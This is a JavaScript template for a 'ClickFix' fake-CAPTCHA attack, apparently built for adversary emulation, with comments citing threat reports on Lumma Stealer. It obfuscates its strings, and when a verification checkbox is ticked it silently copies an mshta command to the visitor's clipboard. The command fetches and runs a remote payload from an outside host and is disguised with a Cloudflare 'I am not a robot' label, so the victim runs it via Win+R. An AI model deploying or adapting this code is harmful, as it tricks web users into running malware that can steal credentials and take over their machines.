// This template will be further obfuscated
// Populates user clipboard with malicious command to execute via Win+R
// CTI references:
//  - https://unit42.paloaltonetworks.com/preventing-clickfix-attack-vector/
//  - https://blog.qualys.com/vulnerabilities-threat-research/2024/10/20/unmasking-lumma-stealer-analyzing-deceptive-tactics-with-fake-captcha

const LETTER5="C",LETTER2="r",LETTER8="d",LETTER10="g",LETTER3="o",LETTER1="f",LETTER4="m",
    LETTER6="h",LETTER7="a",LETTER11="t",LETTER9="e",
    FROMCHARCODE_STR_PLACEHOLDER=LETTER1+LETTER2+LETTER3+LETTER4+LETTER5+LETTER6+LETTER7+LETTER2+LETTER5+LETTER3+LETTER8+LETTER9,
    GET_STR_PLACEHOLDER=LETTER10+LETTER9+LETTER11;
const OBF_STRING_MAP=new Map([
    [0x07,OBF"createElement"OBF],
    [0x09,OBF"indexOf"OBF],
    [0x0a,OBF" Chrome/"OBF],
    [0x0b,OBF"setTimeout"OBF],
    [0x0c,""],
    [0x0d,OBF"verification-flow"OBF],
    [0x0e,OBF"src"OBF],
    [0x0f,OBF"id"OBF],
    [0x10,OBF"iframe"OBF],
    [0x11,OBF"select"OBF],
    [0x12,OBF"body"OBF],
    [0x13,OBF"createElement"OBF],
    [0x14,OBF"style"OBF],
    [0x15,OBF"textarea"OBF],
    [0x16,OBF"visible"OBF],
    [0x17,OBF"hidden"OBF],
    [0x18,OBF"documentElement"OBF],
    [0x19,OBF"getElementById"OBF],
    [0x1a,OBF"overflow"OBF],
    [0x1b,OBF"removeChild"OBF],
    [0x1c,OBF"appendChild"OBF],
    [0x1d,OBF"scrollTop"OBF],
    [0x1e,OBF"verification-flow"OBF],
    [0x1f,OBF"parentNode"OBF],
    [0x20,OBF"fromCharCode"OBF],
    [0x21,OBF"value"OBF],
    [0x22,OBF"0"OBF],
    [0x23,OBF"fixed"OBF],
    [0x24,OBF"error"OBF],
    [0x25,OBF"opacity"OBF],
    [0x26,OBF"addEventListener"OBF],
    [0x27,OBF"change"OBF],
    [0x28,OBF"block"OBF],
    [0x29,OBF"instructions-elem"OBF],
    [0x2a,OBF"mshta https://ingensolutionscorp.com/files/sh2cu28aj &&      Verification: I am not a robot - CloudFlare Verification ID: EF4CFBB8"OBF],
    [0x2b,OBF"clipboard"OBF],
    [0x2c,OBF"verif-toggle"OBF],
    [0x2d,OBF"removeChild"OBF],
    [0x2e,OBF"copy"OBF],
    [0x2f,OBF"position"OBF],
    [0x30,OBF"Unable to process instructions"OBF],
    [0x31,OBF"execCommand"OBF],
    [0x32,OBF"display"OBF],
    [0x33,OBF"currentTarget"OBF],
    [0x35,OBF"none"OBF],
    [0x36,OBF"checked"OBF],
    [0x37,OBF"writeText"OBF]
]);
function FetchString_func(FetchString_param){
    // return OBF_STRING_MAP.get(FetchString_param)
    return OBF_STRING_MAP[GET_STR_PLACEHOLDER](FetchString_param);
}
function copyToClipboard(textToCopy){
    // const sacrificialTextArea=document.createElement("textarea");
    const sacrificialTextArea=document[FetchString_func(0x07)](FetchString_func(0x15));
    // sacrificialTextArea.value=textToCopy;
    sacrificialTextArea[FetchString_func(0x21)]=textToCopy;
    // sacrificialTextArea.style.position = "fixed";
    sacrificialTextArea[FetchString_func(0x14)][FetchString_func(0x2f)]=FetchString_func(0x23);
    // sacrificialTextArea.style.opacity = "0";
    sacrificialTextArea[FetchString_func(0x14)][FetchString_func(0x25)]=FetchString_func(0x22);
    // document.body.appendChild(sacrificialTextArea);
    document[FetchString_func(0x12)][FetchString_func(0x1c)](sacrificialTextArea);
    // sacrificialTextArea.select();
    sacrificialTextArea[FetchString_func(0x11)]();
    try{
        // document.execCommand('copy');
        document[FetchString_func(0x31)](FetchString_func(0x2e));
    }catch(caughtError){
        // console.error('Unable to process instructions', err);
        console[FetchString_func(0x24)](FetchString_func(0x30),caughtError);
    }finally{
        // document.body.removeChild(sacrificialTextArea);
        document[FetchString_func(0x12)][FetchString_func(0x2d)](sacrificialTextArea);
    }
}

// const instructionsElem = document.getElementById('instructions-elem');
const instructionsElem=document[FetchString_func(0x19)](FetchString_func(0x29));

// document.getElementById('verif-toggle').addEventListener('change', () => {
document[FetchString_func(0x19)](FetchString_func(0x2c))[FetchString_func(0x26)](FetchString_func(0x27),()=>{
    // if (event.currentTarget.checked) 
    if (event[FetchString_func(0x33)][FetchString_func(0x36)]){
        // instructionsElem.style.display = 'block';
        instructionsElem[FetchString_func(0x14)][FetchString_func(0x32)]=FetchString_func(0x28);
        // let instructionTextToCopy = "mshta https://ingensolutionscorp.com/files/sh2cu28aj &&      Verification: I am not a robot - CloudFlare Verification ID: EF4CFBB8";
        let instructionTextToCopy=FetchString_func(0x2a);
        // if (navigator.clipboard)
        if (navigator[FetchString_func(0x2b)]){
            // navigator.clipboard.writeText(instructionTextToCopy);
            navigator[FetchString_func(0x2b)][FetchString_func(0x37)](instructionTextToCopy);
        }else{
            // copyToClipboard(instructionTextToCopy);
            copyToClipboard(instructionTextToCopy);
        }
    }else{
        // instructionsElem.style.display = 'none';
        instructionsElem[FetchString_func(0x14)][FetchString_func(0x32)]=FetchString_func(0x35);
    }
});
